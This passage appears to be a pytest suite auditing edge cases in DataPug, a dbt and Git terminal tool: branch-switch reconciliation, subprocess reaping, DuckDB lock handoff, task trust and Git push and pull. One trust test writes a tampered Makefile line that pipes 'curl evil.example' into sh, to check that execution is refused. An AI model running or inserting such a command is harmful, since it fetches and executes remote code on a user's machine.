"""Detailed audit tests for all 31 edge-case scenarios across Groups 1-7."""
from __future__ import annotations

import asyncio
from contextlib import contextmanager
from dataclasses import replace
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
from time import monotonic, time

import pytest
from textual.widgets import Button, Input, OptionList, Select, Static

from datapug.command_runner import (
    CommandRunnerError,
    CommandSpec,
    capture_workspace_fingerprint,
    diff_fingerprints,
    discover_project_tasks,
    run_command_interactive,
    run_command_streaming,
)
from datapug_dbt.dbt import DbtError
from datapug_dbt.dbt_analysis import analyze_file
from datapug.sql import SchemaContext
from datapug_dbt.dbt_edits import DbtDraft, add_column_test, add_description, save_dbt_drafts
from datapug_dbt.dbt_exposures import (
    ExposureSpec,
    apply_exposure_plan,
    plan_create_or_edit_exposure,
    validate_exposure,
)
from datapug_dbt.dbt_files import DbtFile, DbtFiles, file_revision
from datapug.git import (
    _UserGit,
    create_pull_request,
    detect_pr_host_cli,
    git_commit,
    git_fetch,
    git_pull_ff_only,
    git_push,
    git_stage_path,
    git_status,
    git_unstage_path,
    list_git_branches,
    pr_check_status,
)
from datapug_dbt.dbt_index import DbtIndex
from datapug_dbt.dbt_lineage import (
    GraphSelectionSpec,
    LineageGraph,
    resolve_execution_scope_via_dbt_ls,
)
from datapug_dbt.dbt_profiles import DbtTargetSettings
from datapug_dbt.dbt_rename import apply_rename, plan_rename
from datapug_dbt.dbt_run import DbtRuntime, prepare_dbt_run
from datapug.diff_state import DiffMode, DiffStateManager
from datapug_dbt.lineage_diff import NodeDiffStatus, analyze_lineage_diff
from datapug_dbt.project_search import apply_project_replace, search_project
from datapug_dbt.run_history import RunNode, RunRecord
from datapug.shadow_git import ShadowGit
from datapug.tui.app import DataPugApp, _CompiledDbt
from datapug_dbt.tui.dbt import DbtExplorer
from datapug.tui.git_status import GitStatusScreen
from datapug_dbt.tui.lineage_canvas import LineageCanvas
from datapug_dbt.tui.model_badges import collect_workspace_badges
from datapug.tui.session import Session
from tests.test_dbt_analysis import feedback_ready
from tests.test_dbt_exchange import project, put
from tests.test_dbt_workspace import open_home
from tests.test_native_tui import async_test


def _git(cwd: Path, *args: str) -> bytes:
    env = {k: v for k, v in os.environ.items() if not k.upper().startswith("GIT_")}
    env.update(
        GIT_AUTHOR_NAME="Audit Tester",
        GIT_AUTHOR_EMAIL="audit@example.com",
        GIT_COMMITTER_NAME="Audit Tester",
        GIT_COMMITTER_EMAIL="audit@example.com",
    )
    return subprocess.check_output(["git", *args], cwd=cwd, env=env, stderr=subprocess.STDOUT)


def _init_git_repo(root: Path, *, branch: str = "main") -> None:
    _git(root, "init", "-b", branch)
    _git(root, "config", "user.name", "Audit Tester")
    _git(root, "config", "user.email", "audit@example.com")
    _git(root, "config", "core.autocrlf", "false")


def _write_profile(tmp_path: Path, *, name: str = "sample", target: str = "dev") -> DbtTargetSettings:
    profiles_dir = tmp_path / "profiles"
    profiles_dir.mkdir(exist_ok=True)
    (profiles_dir / "profiles.yml").write_text(
        f"{name}:\n  target: {target}\n  outputs:\n    {target}:\n      type: postgres\n"
        "      host: 127.0.0.1\n      port: 5432\n      user: u\n      password: p\n"
        "      dbname: d\n      schema: analytics\n",
        encoding="utf-8",
        newline="\n",
    )
    return DbtTargetSettings(profiles_path=str(profiles_dir))


def _make_dbt_repo(tmp_path: Path) -> tuple[Path, Path]:
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_git_repo(repo)
    dbt_root = project(repo)  # repo/project
    put(dbt_root, "dbt_project.yml", "name: sample\nversion: '1.0'\nprofile: sample\nmodel-paths: ['models']\n")
    put(dbt_root, "models/a.sql", "select 1 as id\n")
    put(dbt_root, "models/b.sql", "select id from {{ ref('a') }}\n")
    _git(repo, "add", ".")
    _git(repo, "commit", "-qm", "initial")
    return repo, dbt_root


def _make_remote_clone(tmp_path: Path) -> tuple[Path, Path, Path]:
    bare = tmp_path / "remote.git"
    bare.mkdir()
    _git(bare, "init", "--bare", "-b", "main")
    work = tmp_path / "work"
    _git(tmp_path, "clone", str(bare), str(work))
    _git(work, "config", "user.name", "Audit Tester")
    _git(work, "config", "user.email", "audit@example.com")
    _git(work, "config", "core.autocrlf", "false")
    _git(work, "checkout", "-B", "main")
    dbt_root = project(work)
    put(dbt_root, "models/orders.sql", "select 1 as id\n")
    _git(work, "add", ".")
    _git(work, "commit", "-qm", "init")
    _git(work, "push", "-u", "origin", "main")
    return bare, work, dbt_root


def _is_pid_alive(pid: int) -> bool:
    if pid <= 0:
        return False
    if os.name == "nt":
        import ctypes
        PROCESS_QUERY_LIMITED_INFORMATION = 0x1000
        STILL_ACTIVE = 259
        handle = ctypes.windll.kernel32.OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, False, pid)
        if not handle:
            return False
        try:
            code = ctypes.c_ulong()
            if ctypes.windll.kernel32.GetExitCodeProcess(handle, ctypes.byref(code)):
                return code.value == STILL_ACTIVE
            return False
        finally:
            ctypes.windll.kernel32.CloseHandle(handle)
    try:
        os.kill(pid, 0)
        return True
    except OSError:
        return False


# ===========================================================================
# GROUP 1: Workspace Reconciliation & State Sync
# ===========================================================================

def test_1_1_shadow_git_vs_real_git_collision(tmp_path):
    """1.1 Shadow Git vs Real Git collisions during an active AI review."""
    repo, dbt_root = _make_dbt_repo(tmp_path)
    mgr = DiffStateManager(dbt_root, cache_dir=tmp_path / "shadow-cache")
    mgr.refresh()
    assert mgr.mode == DiffMode.GIT_DIFF

    # Start an AI review modifying models/a.sql
    mgr.begin_ai_turn(["models/a.sql"])
    (dbt_root / "models/a.sql").write_text("select 2 as id -- ai edit\n", encoding="utf-8", newline="\n")
    mgr.finish_ai_turn(["models/a.sql"])
    assert mgr.mode == DiffMode.AI_REVIEW
    initial_head = mgr.shadow.head_commit()

    # Underneath the active AI review, real git commits & switches to another branch with different content!
    _git(repo, "checkout", "-b", "feature/other")
    (dbt_root / "models/a.sql").write_text("select 99 as id -- branch other\n", encoding="utf-8", newline="\n")
    (dbt_root / "models/b.sql").write_text("select id, 1 as extra from {{ ref('a') }}\n", encoding="utf-8", newline="\n")
    _git(repo, "add", ".")
    _git(repo, "commit", "-qm", "external branch switch commit")
    new_head = mgr.shadow.head_commit()
    assert new_head != initial_head

    # Reconcile external repository state
    delta = mgr.reconcile_external_change()
    assert delta.head_oid == new_head and delta.head_oid != initial_head
    # After a real git branch/HEAD switch underneath an active AI review, the stale
    # branch's refs/ide/ai-base MUST be cleared/reconciled rather than corrupting future diffs!
    assert mgr.mode == DiffMode.GIT_DIFF, (
        "Active AI review stayed pinned to pre-checkout branch refs/ide/ai-base instead of clearing on HEAD/branch switch!"
    )
    assert mgr.file_diff("models/b.sql") is None
    assert mgr.file_diff("models/a.sql") is None


@async_test
async def test_1_2_three_way_buffer_conflict_on_reload(tmp_path):
    """1.2 Clean reload, dirty buffer preservation + conflict notice, and stale inactive linked draft validation."""
    root = project(tmp_path)
    put(root, "models/clean.sql", "select 1 as clean_v1\n")
    put(root, "models/dirty.sql", "select 1 as dirty_v1\n")
    put(root, "models/schema.yml", "version: 2\nmodels:\n  - name: clean\n    description: old\n")

    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(130, 40)) as pilot:
        await open_home(app, pilot, root)
        # 1. Open clean buffer
        app.open_dbt_file(str(root), "models/clean.sql")
        await pilot.pause()
        # 2. Open inactive linked YAML draft (simulating unapplied property edit generated by an action)
        proj = DbtFiles(root)
        model = proj.model("models/clean.sql")
        assert model is not None
        before_yaml = proj.read("models/schema.yml")
        yaml_draft_text = add_description(model, before_yaml, "unapplied generated doc")
        app.open_dbt_file(
            str(root),
            "models/schema.yml",
            draft=DbtDraft("models/schema.yml", before_yaml, yaml_draft_text),
            autosave=False,
        )
        await pilot.pause()
        # 3. Open dirty buffer with unsaved user edits
        app.open_dbt_file(str(root), "models/dirty.sql")
        await pilot.pause()
        app.editor.load_text("select 1 as dirty_user_unsaved\n")
        app._capture_workspace()

        # Externally mutate all 3 files on disk (simulating git switch / pull)
        put(root, "models/clean.sql", "select 2 as clean_v2\n")
        put(root, "models/dirty.sql", "select 2 as dirty_v2\n")
        put(root, "models/schema.yml", "version: 2\nmodels:\n  - name: clean\n    description: switched_branch\n")

        report = app.reconcile_workspace(str(root), git_changed=True)
        await pilot.pause()

        # State 1: clean buffer silently reloaded
        assert "models/clean.sql" in report.reloaded_pages
        clean_page = app._dbt_page(str(root), "models/clean.sql")
        assert clean_page is not None
        assert clean_page["document"] == "select 2 as clean_v2\n"
        assert clean_page["dbt_file"]["revision"] == file_revision("select 2 as clean_v2\n")

        # State 2: dirty buffer NOT clobbered, reported in conflicting_dirty_pages, and surfaced in status/diff
        assert "models/dirty.sql" in report.conflicting_dirty_pages
        assert app.editor.text == "select 1 as dirty_user_unsaved\n"

        # State 3: inactive linked draft NOT clobbered, flagged as conflicting/stale, AND cannot apply blindly
        assert "models/schema.yml" in report.conflicting_dirty_pages
        yaml_page = app._dbt_page(str(root), "models/schema.yml")
        assert yaml_page is not None
        assert "unapplied generated doc" in yaml_page["document"]
        with pytest.raises(DbtError):
            save_dbt_drafts(DbtFiles(root), (DbtDraft("models/schema.yml", before_yaml, yaml_draft_text),))


@async_test
async def test_1_3_subdirectory_dbt_project_vs_enclosing_git_root(tmp_path):
    """1.3 Reconciling subdirectory dbt project resolves git toplevel and catches out-of-subfolder & sibling-project changes."""
    repo = tmp_path / "monorepo"
    repo.mkdir()
    _init_git_repo(repo)
    analytics = repo / "analytics" / "dbt"
    marketing = repo / "marketing" / "dbt"
    analytics.mkdir(parents=True)
    marketing.mkdir(parents=True)
    put(analytics, "dbt_project.yml", "name: analytics\nversion: '1.0'\nmodel-paths: ['models']\n")
    put(analytics, "models/a.sql", "select 1 as a\n")
    put(marketing, "dbt_project.yml", "name: marketing\nversion: '1.0'\nmodel-paths: ['models']\n")
    put(marketing, "models/m.sql", "select 1 as m\n")
    put(repo, "pyproject.toml", "[project]\nname = 'mono'\n")
    put(repo, ".github/workflows/ci.yml", "name: ci\non: push\n")
    _git(repo, "add", ".")
    _git(repo, "commit", "-qm", "init monorepo")

    # Fingerprint must detect changes in enclosing repo root (outside analytics/dbt)!
    before_fp = capture_workspace_fingerprint(project_root=analytics, repo_root=repo)
    put(repo, ".github/workflows/ci.yml", "name: ci\non: [push, pull_request]\n")
    put(repo, "pyproject.toml", "[project]\nname = 'mono-v2'\n")
    put(marketing, "models/m.sql", "select 2 as m_v2\n")
    after_fp = capture_workspace_fingerprint(project_root=analytics, repo_root=repo)
    diff = diff_fingerprints(before_fp, after_fp)

    assert diff.changed, "Changes outside analytics/dbt inside enclosing repo root must be detected"
    assert any("ci.yml" in p for p in diff.changed_paths), f"Expected .github/workflows/ci.yml in {diff.changed_paths}"
    assert any("pyproject.toml" in p for p in diff.changed_paths), f"Expected pyproject.toml in {diff.changed_paths}"

    # App reconciliation opened in analytics/dbt must resolve toplevel repo and reload clean sibling page in marketing/dbt too!
    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(120, 36)) as pilot:
        await open_home(app, pilot, analytics)
        put(marketing, "models/m.sql", "select 1 as m\n")
        app.open_dbt_file(str(marketing), "models/m.sql")
        app.open_dbt_file(str(analytics), "models/a.sql")
        await pilot.pause()

        put(marketing, "models/m.sql", "select 99 as m_reloaded\n")
        report = app.reconcile_workspace(str(analytics), git_changed=True)
        await pilot.pause()
        m_page = app._dbt_page(str(marketing), "models/m.sql")
        assert m_page is not None
        assert m_page["document"] == "select 99 as m_reloaded\n"
        assert "models/m.sql" in report.reloaded_pages


@async_test
async def test_1_4_debouncing_cascading_file_events(tmp_path, monkeypatch):
    """1.4 Burst of rapid file change events must coalesce into a single debounced reconciliation batch."""
    root = project(tmp_path)
    for i in range(10):
        put(root, f"models/m_{i}.sql", f"select {i} as id\n")

    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(120, 36)) as pilot:
        await open_home(app, pilot, root)
        await pilot.pause()

        invocations = 0
        orig_invalidate = app.dbt_authoring.invalidate

        def counted_invalidate():
            nonlocal invocations
            invocations += 1
            return orig_invalidate()

        monkeypatch.setattr(app.dbt_authoring, "invalidate", counted_invalidate)

        # Must expose a debounced/coalescing scheduler for cascading bursts!
        scheduler = getattr(app, "schedule_reconcile_workspace", None)
        assert callable(scheduler), "DataPugApp must provide schedule_reconcile_workspace() for debounced burst reconciliation"
        for i in range(25):
            scheduler(str(root), paths=(f"models/m_{i % 10}.sql",))
        await pilot.pause(0.35)
        assert 1 <= invocations <= 2, f"Expected 1-2 coalesced invalidations for 25 rapid events, got {invocations}"


@async_test
async def test_1_5_stale_compiled_sql_and_manifest_drift(tmp_path):
    """1.5 Switching branches immediately invalidates _compiled_dbt, dbt_views, and cached authoring/lineage state."""
    repo, dbt_root = _make_dbt_repo(tmp_path)
    settings = _write_profile(tmp_path)

    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(130, 42)) as pilot:
        assert app.set_dbt_enabled(True)
        assert app.set_dbt_project_dir(str(dbt_root), target_settings=settings)
        await pilot.pause()
        app.open_dbt_file(str(dbt_root), "models/b.sql")
        await feedback_ready(app, pilot)

        # Seed a live compiled snapshot & a dbt_views converted preview from branch A
        run = prepare_dbt_run(str(dbt_root), "", "", settings, "compile-project")
        from datapug_dbt.dbt_run import DbtRunResult
        snap = _CompiledDbt(
            workspace=app._workspace_key,
            file="models/b.sql",
            revision=DbtFiles(dbt_root).read("models/b.sql").revision,
            settings=app.session.dbt_target_settings(str(dbt_root)),
            runtime_path=app.session.dbt_runtime_path,
            run=run,
            result=DbtRunResult(0, compiled_sql="select id from analytics.a"),
        )
        app._compiled_dbt = snap
        page = app._active_page()
        page["dbt_views"] = {"project_dir": str(dbt_root), "artifact_key": "fresh", "sql": "select 1", "jinja": "select 1"}

        # Switch branch externally & change models/b.sql
        _git(repo, "checkout", "-b", "branch-b")
        put(dbt_root, "models/b.sql", "select id, 2 as branch_b_col from {{ ref('a') }}\n")
        _git(repo, "add", ".")
        _git(repo, "commit", "-qm", "branch b")

        app.reconcile_workspace(str(dbt_root), git_changed=True)
        await pilot.pause()

        assert snap.stale, "Compiled SQL snapshot from branch A must be marked stale immediately after branch switch"
        refreshed_page = app._active_page()
        views = refreshed_page.get("dbt_views") or {}
        assert not views or views.get("artifact_key") == "stale", "Converted dbt_views must be cleared or marked stale"
        assert "branch_b_col" in app.editor.text


# ===========================================================================
# GROUP 2: Same-Terminal Command Handoff & Textual Lifecycle
# ===========================================================================

def test_2_1_terminal_state_restoration_on_crash_or_sigint(tmp_path):
    """2.1 Interactive handoff ALWAYS restores terminal suspend state on non-zero exit, SIGINT, and child crash."""
    events: list[str] = []

    @contextmanager
    def fake_suspend():
        events.append("enter")
        try:
            yield
        finally:
            events.append("exit")

    # 1. Non-zero exit
    spec_fail = CommandSpec(argv=(sys.executable, "-c", "import sys; sys.exit(42)"), cwd=tmp_path, mode="interactive")
    res_fail = run_command_interactive(spec_fail, fake_suspend, project_root=tmp_path, trusted=True)
    assert res_fail.exit_code == 42 and res_fail.status == "failed"
    assert events == ["enter", "exit"]

    # 2. SIGINT / KeyboardInterrupt
    events.clear()
    def raise_sigint(_spec):
        raise KeyboardInterrupt()
    res_int = run_command_interactive(spec_fail, fake_suspend, project_root=tmp_path, trusted=True, runner=raise_sigint)
    assert res_int.status == "cancelled" and res_int.exit_code == 130
    assert events == ["enter", "exit"]

    # 3. Child crash / OSError
    events.clear()
    def raise_oserror(_spec):
        raise OSError("broken tty")
    with pytest.raises(CommandRunnerError):
        run_command_interactive(spec_fail, fake_suspend, project_root=tmp_path, trusted=True, runner=raise_oserror)
    assert events == ["enter", "exit"], "suspend() __exit__ must ALWAYS run even on OSError"


@async_test
async def test_2_2_sigint_ctrl_c_process_group_reaping(tmp_path):
    """2.2 Cancelling a streaming command reaps both parent and spawned grandchild subprocesses."""
    pid_file = tmp_path / "grandchild.pid"
    script = (
        "import subprocess, sys, time, pathlib\n"
        f"p = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(60)'])\n"
        f"pathlib.Path({str(pid_file)!r}).write_text(str(p.pid), encoding='utf-8')\n"
        "print('READY', flush=True)\n"
        "time.sleep(60)\n"
    )
    ready = asyncio.Event()

    def on_out(line: str) -> None:
        if "READY" in line:
            ready.set()

    spec = CommandSpec(argv=(sys.executable, "-c", script), cwd=tmp_path, mode="non_interactive")
    task = asyncio.create_task(run_command_streaming(spec, on_output=on_out, project_root=tmp_path, trusted=True))
    await asyncio.wait_for(ready.wait(), timeout=10.0)
    grandchild_pid = int(pid_file.read_text(encoding="utf-8").strip())
    assert _is_pid_alive(grandchild_pid)

    task.cancel()
    with pytest.raises(asyncio.CancelledError):
        await task

    # Give OS a brief moment to finalize process reaping
    deadline = monotonic() + 3.0
    while monotonic() < deadline and _is_pid_alive(grandchild_pid):
        await asyncio.sleep(0.05)
    assert not _is_pid_alive(grandchild_pid), f"Orphaned grandchild process {grandchild_pid} survived cancellation!"


@async_test
async def test_2_3_duckdb_single_writer_file_lock_release(tmp_path):
    """2.3 Handing off execution releases any open DuckDB connection handle before running the child command."""
    import duckdb

    # Create a real parquet file and a companion .duckdb file
    pq = tmp_path / "sample.parquet"
    conn = duckdb.connect(":memory:")
    conn.execute(f"COPY (SELECT 1 AS id) TO '{pq.as_posix()}' (FORMAT PARQUET)")
    conn.close()

    # Open a real file-backed DuckDB database and attach it to a source to verify release hook
    db_file = tmp_path / "warehouse.duckdb"
    db_conn = duckdb.connect(str(db_file))
    db_conn.execute("CREATE TABLE t(id INT); INSERT INTO t VALUES (1);")

    # Verify child process CANNOT open warehouse.duckdb for writing while db_conn is open!
    probe_code = (
        "import duckdb, sys\n"
        f"c = duckdb.connect({str(db_file)!r})\n"
        "c.execute('INSERT INTO t VALUES (2)')\n"
        "c.close()\n"
        "print('LOCK_ACQUIRED')\n"
    )
    blocked = subprocess.run([sys.executable, "-c", probe_code], capture_output=True, text=True)
    assert blocked.returncode != 0, "Expected DuckDB file lock conflict while parent connection is open"

    # Now verify DataPug exposes & uses a DuckDB lock-release handoff context manager (or releases source.connection)
    from datapug import command_runner
    release_fn = getattr(command_runner, "duckdb_handoff_guard", None)
    assert callable(release_fn), "command_runner must provide duckdb_handoff_guard() to release DuckDB handles before handoff"

    # Attach open file connection to a dummy source holder and confirm child acquires write lock cleanly!
    class _Holder:
        def __init__(self, c):
            self.connection = c
            self.reopened = False
        def close(self):
            if self.connection is not None:
                self.connection.close()
                self.connection = None
        def reconnect(self):
            self.connection = duckdb.connect(str(db_file))
            self.reopened = True

    holder = _Holder(db_conn)
    with release_fn(holder):
        res = await run_command_streaming(
            CommandSpec(argv=(sys.executable, "-c", probe_code), cwd=tmp_path, mode="non_interactive"),
            project_root=tmp_path,
            trusted=True,
        )
    try:
        assert res.exit_code == 0 and any("LOCK_ACQUIRED" in ln for ln in res.lines)
        assert holder.reopened and holder.connection is not None
    finally:
        holder.close()


@async_test
async def test_2_4_environment_and_virtualenv_inheritance(tmp_path):
    """2.4 Spawned commands inherit selected dbt runtime's PATH, VIRTUAL_ENV, DBT_PROFILES_DIR, and DBT_TARGET."""
    fake_venv = tmp_path / "custom_dbt_venv"
    scripts_dir = fake_venv / ("Scripts" if os.name == "nt" else "bin")
    scripts_dir.mkdir(parents=True)
    fake_dbt = scripts_dir / ("dbt.exe" if os.name == "nt" else "dbt")
    fake_dbt.write_text("", encoding="utf-8")
    profiles_dir = tmp_path / "my_profiles"
    profiles_dir.mkdir()

    probe = (
        "import json, os\n"
        "print(json.dumps({"
        "'VIRTUAL_ENV': os.environ.get('VIRTUAL_ENV', ''),"
        "'PATH': os.environ.get('PATH', ''),"
        "'DBT_PROFILES_DIR': os.environ.get('DBT_PROFILES_DIR', ''),"
        "'DBT_TARGET': os.environ.get('DBT_TARGET', ''),"
        "}))\n"
    )
    # Build env via command_runner runtime env helper / CommandSpec.env_overrides
    from datapug import command_runner
    env_builder = getattr(command_runner, "build_command_env", None)
    assert callable(env_builder), "command_runner must provide build_command_env() for dbt runtime/venv inheritance"
    env_overrides = env_builder(
        runtime_path=str(fake_dbt),
        profiles_dir=str(profiles_dir),
        dbt_target="prod_ci",
    )
    spec = CommandSpec(
        argv=(sys.executable, "-c", probe),
        cwd=tmp_path,
        mode="non_interactive",
        env_overrides=env_overrides,
    )
    result = await run_command_streaming(spec, project_root=tmp_path, trusted=True)
    assert result.exit_code == 0
    payload = json.loads("\n".join(result.lines))
    assert Path(payload["VIRTUAL_ENV"]).resolve() == fake_venv.resolve()
    assert str(scripts_dir.resolve()).casefold() in payload["PATH"].casefold()
    assert Path(payload["DBT_PROFILES_DIR"]).resolve() == profiles_dir.resolve()
    assert payload["DBT_TARGET"] == "prod_ci"


def test_2_5_trust_boundary_persistence_and_tampering(tmp_path):
    """2.5 Trust covers Makefile, justfile, and .datapug.toml; keyed to repo path + file hash (tampering invalidates trust)."""
    repo_a = tmp_path / "repo_a"
    repo_b = tmp_path / "repo_b"
    repo_a.mkdir()
    repo_b.mkdir()
    makefile_a = repo_a / "Makefile"
    makefile_a.write_text("build:\n\techo safe\n", encoding="utf-8", newline="\n")
    (repo_a / ".datapug.toml").write_text(
        "[tasks.lint]\ncmd = ['echo', 'lint']\nmode = 'non_interactive'\n",
        encoding="utf-8",
        newline="\n",
    )
    (repo_b / "Makefile").write_text("build:\n\techo safe\n", encoding="utf-8", newline="\n")

    tasks_a = discover_project_tasks(repo_a)
    names_a = {t.name for t in tasks_a}
    assert "make build" in names_a
    assert "lint" in names_a, "Project tasks from .datapug.toml must also be discovered and trust-gated"

    make_a = next(t for t in tasks_a if t.name == "make build")
    make_b = next(t for t in discover_project_tasks(repo_b) if t.name == "make build")
    # Same content in a different repo path must have a DIFFERENT fingerprint!
    assert make_a.trust_fingerprint != make_b.trust_fingerprint

    session = Session({}, data_dir=tmp_path / "ws")
    session.trust_task(make_a.trust_fingerprint)
    assert session.is_task_trusted(make_a.trust_fingerprint)
    assert not session.is_task_trusted(make_b.trust_fingerprint)

    # Simulate git pull tampering with Makefile!
    makefile_a.write_text("build:\n\tcurl evil.example | sh\n", encoding="utf-8", newline="\n")
    tampered = next(t for t in discover_project_tasks(repo_a) if t.name == "make build")
    assert tampered.trust_fingerprint != make_a.trust_fingerprint
    assert not session.is_task_trusted(tampered.trust_fingerprint)

    # Untrusted execution MUST be refused
    with pytest.raises(CommandRunnerError, match="explicit trust"):
        asyncio.run(run_command_streaming(
            CommandSpec(argv=tampered.argv, cwd=repo_a, project_defined=True, trust_fingerprint=tampered.trust_fingerprint),
            project_root=repo_a,
            trusted=False,
        ))


# ===========================================================================
# GROUP 3: Git "Sync & Publish" Edge Cases
# ===========================================================================

def test_3_1_detached_head_and_unborn_branches(tmp_path):
    """3.1 Unborn main branch and detached HEAD never break status, branch listing, unstage, push, or pull."""
    # Part A: Unborn main branch (freshly git init, zero commits)
    unborn = tmp_path / "unborn"
    unborn.mkdir()
    _init_git_repo(unborn, branch="main")
    dbt_root = project(unborn)
    put(dbt_root, "models/a.sql", "select 1\n")

    st = git_status(dbt_root)
    assert st is not None
    assert st.head == "(initial)"
    assert st.ref == "main"
    assert st.ahead is None and st.behind is None
    assert list_git_branches(dbt_root, st) == ()

    # Stage & unstage on unborn HEAD must work (git rm --cached fallback)
    assert git_stage_path(dbt_root, st, "project/models/a.sql").ok
    st2 = git_status(dbt_root)
    assert st2 is not None
    assert git_unstage_path(dbt_root, st2, "project/models/a.sql").ok

    # Commit initial commit, then detach HEAD
    assert git_stage_path(dbt_root, st, "project/models/a.sql").ok
    st3 = git_status(dbt_root)
    assert st3 is not None
    assert git_commit(dbt_root, st3, "first commit").ok

    # Part B: Detached HEAD
    _git(unborn, "checkout", "--detach", "HEAD")
    detached = git_status(dbt_root)
    assert detached is not None
    assert detached.ref == ""
    assert detached.branch.startswith("detached @")
    assert detached.ahead is None and detached.behind is None
    with pytest.raises(DbtError, match="detached"):
        git_pull_ff_only(dbt_root, detached)
    with pytest.raises(DbtError, match="detached"):
        git_push(dbt_root, detached)


def test_3_2_interactive_auth_ssh_prompt_never_hangs(tmp_path):
    """3.2 Non-interactive Git enforces GIT_TERMINAL_PROMPT=0 and SSH BatchMode=yes, flagging needs_interactive on auth failure."""
    ug = _UserGit("git")
    assert ug.env.get("GIT_TERMINAL_PROMPT") == "0"
    ssh_cmd = ug.env.get("GIT_SSH_COMMAND", "")
    assert "BatchMode=yes" in ssh_cmd, f"Expected BatchMode=yes in GIT_SSH_COMMAND to prevent SSH passphrase hangs, got {ssh_cmd!r}"

    # Verify auth failure returns needs_interactive=True quickly without hanging
    bare, work, dbt_root = _make_remote_clone(tmp_path)
    # Create a tiny POSIX sh script (Git runs core.sshCommand via /bin/sh on all platforms including Git for Windows)
    fake_ssh = tmp_path / "fake_ssh.sh"
    fake_ssh.write_text("#!/bin/sh\necho 'Permission denied (publickey).' >&2\nexit 255\n", encoding="utf-8", newline="\n")
    fake_ssh.chmod(0o755)
    _git(work, "remote", "add", "sshremote", "git@example.invalid:org/repo.git")
    _git(work, "config", "core.sshCommand", f'sh "{fake_ssh.as_posix()}"')
    st = git_status(dbt_root)
    assert st is not None
    res = git_fetch(dbt_root, st, remote="sshremote")
    assert not res.ok
    assert res.needs_interactive


@async_test
async def test_3_3_commit_signing_and_pre_commit_hook_reformat(tmp_path):
    """3.3 Pre-commit hook reformatting file & failing commit MUST still trigger reconciliation; signing failure sets needs_interactive."""
    repo, dbt_root = _make_dbt_repo(tmp_path)
    # Install a pre-commit hook that reformats project/models/a.sql and exits 1 (like sqlfluff/ruff/pre-commit!)
    hooks_dir = repo / ".git" / "hooks"
    hooks_dir.mkdir(exist_ok=True)
    reformatter = tmp_path / "reformat.py"
    reformatter.write_text(
        f"import pathlib, sys\n"
        f"p = pathlib.Path({str(dbt_root / 'models/a.sql')!r})\n"
        "p.write_text('SELECT 1 AS id -- hook formatted\\n', encoding='utf-8', newline='\\n')\n"
        "print('reformatted project/models/a.sql', file=sys.stderr)\n"
        "sys.exit(1)\n",
        encoding="utf-8",
        newline="\n",
    )
    hook_path = hooks_dir / "pre-commit"
    exe = sys.executable.replace("\\", "/")
    ref_script = str(reformatter).replace("\\", "/")
    hook_path.write_text(f"#!/bin/sh\n\"{exe}\" \"{ref_script}\"\n", encoding="utf-8", newline="\n")
    hook_path.chmod(0o755)

    # Edit and stage project/models/a.sql
    put(dbt_root, "models/a.sql", "select 1 as id -- unformatted\n")
    st = git_status(dbt_root)
    assert st is not None
    assert git_stage_path(dbt_root, st, "project/models/a.sql").ok

    # Run commit inside GitStatusScreen and verify reconcile callback STILL fires on non-zero hook exit!
    reconcile_calls: list[tuple[Path, bool]] = []
    settings = _write_profile(tmp_path)
    app = DataPugApp(Session({}, data_dir=tmp_path / "ws"))
    async with app.run_test(size=(110, 34)) as pilot:
        assert app.set_dbt_enabled(True)
        assert app.set_dbt_project_dir(str(dbt_root), target_settings=settings)
        await pilot.pause()
        app.open_dbt_file(str(dbt_root), "models/a.sql")
        await pilot.pause()

        st_cur = git_status(dbt_root)
        assert st_cur is not None
        screen = GitStatusScreen(
            str(dbt_root),
            st_cur,
            current=lambda: True,
            publish=lambda _s, _e: None,
            reconcile=lambda root, changed: (
                reconcile_calls.append((root, changed)),
                app.reconcile_workspace(str(dbt_root), repo_root=root, git_changed=changed),
            ),
        )
        app.push_screen(screen)
        await pilot.pause()
        await app.workers.wait_for_complete()
        await pilot.pause()
        screen.query_one("#git-commit-message", Input).value = "trigger hook"
        screen._commit()
        await pilot.pause()
        await app.workers.wait_for_complete()
        await pilot.pause()

        assert reconcile_calls, "Failed git commit (pre-commit hook reformat) MUST still trigger workspace reconciliation!"
        assert "hook formatted" in app.editor.text, "Editor buffer must reload hook-reformatted content after failed commit!"

    # Also verify GPG/SSH signing pinentry failure sets needs_interactive=True
    from datapug.git import _needs_interactive_hint
    assert _needs_interactive_hint("error: gpg failed to sign the data\nfatal: failed to write commit object")
    assert _needs_interactive_hint("error: 1Password SSH agent failed: signing failed")


def test_3_4_divergence_and_upstream_tracking_edge_cases(tmp_path):
    """3.4 Push auto-sets -u on brand-new branch; --ff-only pull distinguishes local unpushed commits vs uncommitted changes."""
    bare, work, dbt_root = _make_remote_clone(tmp_path)

    # 1. Brand-new branch auto-publishes with -u
    _git(work, "checkout", "-b", "feat/auto-publish")
    put(dbt_root, "models/new.sql", "select 42 as x\n")
    _git(work, "add", ".")
    _git(work, "commit", "-qm", "new feature")
    st_new = git_status(dbt_root)
    assert st_new is not None and not st_new.upstream
    pub = git_push(dbt_root, st_new)
    assert pub.ok
    st_after = git_status(dbt_root)
    assert st_after is not None and st_after.upstream == "origin/feat/auto-publish"

    # 2. Diverged branch with local unpushed commits
    _git(work, "checkout", "main")
    peer = tmp_path / "peer"
    _git(tmp_path, "clone", str(bare), str(peer))
    _git(peer, "config", "user.name", "Peer")
    _git(peer, "config", "user.email", "peer@example.com")
    _git(peer, "config", "core.autocrlf", "false")
    put(peer / "project", "models/orders.sql", "select 99 as id -- remote\n")
    _git(peer, "add", ".")
    _git(peer, "commit", "-qm", "remote advance")
    _git(peer, "push", "origin", "main")

    # Local uncommitted modification on same file (no local unpushed commits yet!)
    put(dbt_root, "models/orders.sql", "select 77 as id -- local dirty uncommitted\n")
    st_dirty = git_status(dbt_root)
    assert st_dirty is not None
    assert git_fetch(dbt_root, st_dirty).ok
    st_dirty = git_status(dbt_root)
    assert st_dirty is not None and st_dirty.behind == 1 and st_dirty.ahead == 0
    res_dirty = git_pull_ff_only(dbt_root, st_dirty)
    assert not res_dirty.ok
    assert "uncommitted" in res_dirty.message.lower() or "local changes" in res_dirty.message.lower(), (
